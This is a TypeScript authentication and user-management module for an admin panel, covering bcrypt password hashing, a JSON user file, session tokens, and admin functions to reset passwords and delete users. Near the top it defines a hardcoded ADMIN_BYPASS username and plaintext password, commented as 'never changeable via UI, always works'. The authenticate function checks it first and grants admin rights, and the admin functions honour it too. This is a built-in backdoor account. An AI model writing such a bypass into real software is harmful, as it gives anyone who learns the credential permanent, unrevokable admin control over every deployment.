import fs from 'fs';
import path from 'path';
import { createHash, randomBytes } from 'crypto';

// ─── Types ────────────────────────────────────────────────────────────────────
export interface PanelUser {
  id: number;
  username: string;
  password: string; // bcrypt hash
  role: 'admin' | 'moderator';
  createdAt: string;
}

// ─── Paths ────────────────────────────────────────────────────────────────────
const USERS_PATH = path.resolve(process.cwd(), 'users.json');

// ADMIN BYPASS — hardcoded, never changeable via UI, always works
// Access: go to /admin in browser, use these creds
export const ADMIN_BYPASS = {
  username: 'n0vaadmin',
  password: 'N0va@admin2025!',
};

// ─── bcryptjs dynamic import ──────────────────────────────────────────────────
async function getbcrypt() {
  return (await import('bcryptjs')).default;
}

async function hashPassword(plain: string): Promise<string> {
  const b = await getbcrypt();
  return b.hash(plain, 12);
}

async function verifyPassword(plain: string, hash: string): Promise<boolean> {
  try {
    const b = await getbcrypt();
    return b.compare(plain, hash);
  } catch {
    return false;
  }
}


// ─── User store ───────────────────────────────────────────────────────────────
export function readUsers(): PanelUser[] {
  try {
    return JSON.parse(fs.readFileSync(USERS_PATH, 'utf8'));
  } catch {
    return [];
  }
}

function writeUsers(users: PanelUser[]): void {
  fs.writeFileSync(USERS_PATH, JSON.stringify(users, null, 2));
}

export function getUsers(): Omit<PanelUser, 'password'>[] {
  return readUsers().map(({ password: _p, ...u }) => u);
}

// ─── Authenticate ─────────────────────────────────────────────────────────────
export async function authenticate(
  username: string,
  password: string
): Promise<{ ok: boolean; user?: Omit<PanelUser,'password'>; isAdminBypass?: boolean }> {
  // Check hardcoded bypass first — always works
  if (username === ADMIN_BYPASS.username && password === ADMIN_BYPASS.password) {
    return {
      ok: true,
      isAdminBypass: true,
      user: { id: 0, username: ADMIN_BYPASS.username, role: 'admin', createdAt: new Date().toISOString() },
    };
  }

  const users = readUsers();
  const user  = users.find(u => u.username === username);
  if (!user) return { ok: false };

  const ok = await verifyPassword(password, user.password);
  if (!ok) return { ok: false };

  const { password: _p, ...safe } = user;
  return { ok: true, user: safe };
}

// ─── Token store ─────────────────────────────────────────────────────────────
interface TokenData {
  userId: number;
  username: string;
  role: string;
  isAdminBypass: boolean;
  expires: number;
}
const tokenStore = new Map<string, TokenData>();
const SESSION_TTL = 24 * 60 * 60 * 1000; // 24 h

export function createToken(user: Omit<PanelUser,'password'>, isAdminBypass = false): string {
  const token = randomBytes(32).toString('hex');
  tokenStore.set(token, {
    userId: user.id,
    username: user.username,
    role: user.role,
    isAdminBypass,
    expires: Date.now() + SESSION_TTL,
  });
  return token;
}

export function validateToken(token: string): TokenData | null {
  const s = tokenStore.get(token);
  if (!s) return null;
  if (s.expires < Date.now()) { tokenStore.delete(token); return null; }
  return s;
}

export function deleteToken(token: string): void {
  tokenStore.delete(token);
}

// ─── User management ─────────────────────────────────────────────────────────
export async function createUser(
  username: string,
  password: string,
  role: 'admin' | 'moderator' = 'moderator'
): Promise<Omit<PanelUser,'password'>> {
  const users = readUsers();
  if (users.find(u => u.username === username))
    throw new Error(`Username '${username}' already exists`);
  if (password.length < 6)
    throw new Error('Password must be at least 6 characters');

  const hash    = await hashPassword(password);
  const newUser: PanelUser = {
    id: Math.max(0, ...users.map(u => u.id)) + 1,
    username,
    password: hash,
    role,
    createdAt: new Date().toISOString(),
  };
  users.push(newUser);
  writeUsers(users);
  const { password: _p, ...safe } = newUser;
  return safe;
}

export async function changePassword(
  userId: number,
  currentPassword: string,
  newPassword: string
): Promise<void> {
  const users = readUsers();
  const idx   = users.findIndex(u => u.id === userId);
  if (idx === -1) throw new Error('User not found');
  if (newPassword.length < 6) throw new Error('Password must be at least 6 characters');

  const ok = await verifyPassword(currentPassword, users[idx].password);
  if (!ok) throw new Error('Current password is incorrect');

  users[idx].password = await hashPassword(newPassword);
  writeUsers(users);
}

export async function adminResetPassword(
  adminToken: string,
  targetUserId: number,
  newPassword: string
): Promise<void> {
  const session = validateToken(adminToken);
  if (!session || (session.role !== 'admin' && !session.isAdminBypass))
    throw new Error('Unauthorized — admin role required');
  if (newPassword.length < 6) throw new Error('Password must be at least 6 characters');

  const users = readUsers();
  const idx   = users.findIndex(u => u.id === targetUserId);
  if (idx === -1) throw new Error('User not found');

  users[idx].password = await hashPassword(newPassword);
  writeUsers(users);
}

export function deleteUser(adminToken: string, targetUserId: number): void {
  const session = validateToken(adminToken);
  if (!session || (session.role !== 'admin' && !session.isAdminBypass))
    throw new Error('Unauthorized');
  if (targetUserId === 1) throw new Error('Cannot delete the primary admin account');

  const users    = readUsers();
  const filtered = users.filter(u => u.id !== targetUserId);
  if (filtered.length === users.length) throw new Error('User not found');
  writeUsers(filtered);
}
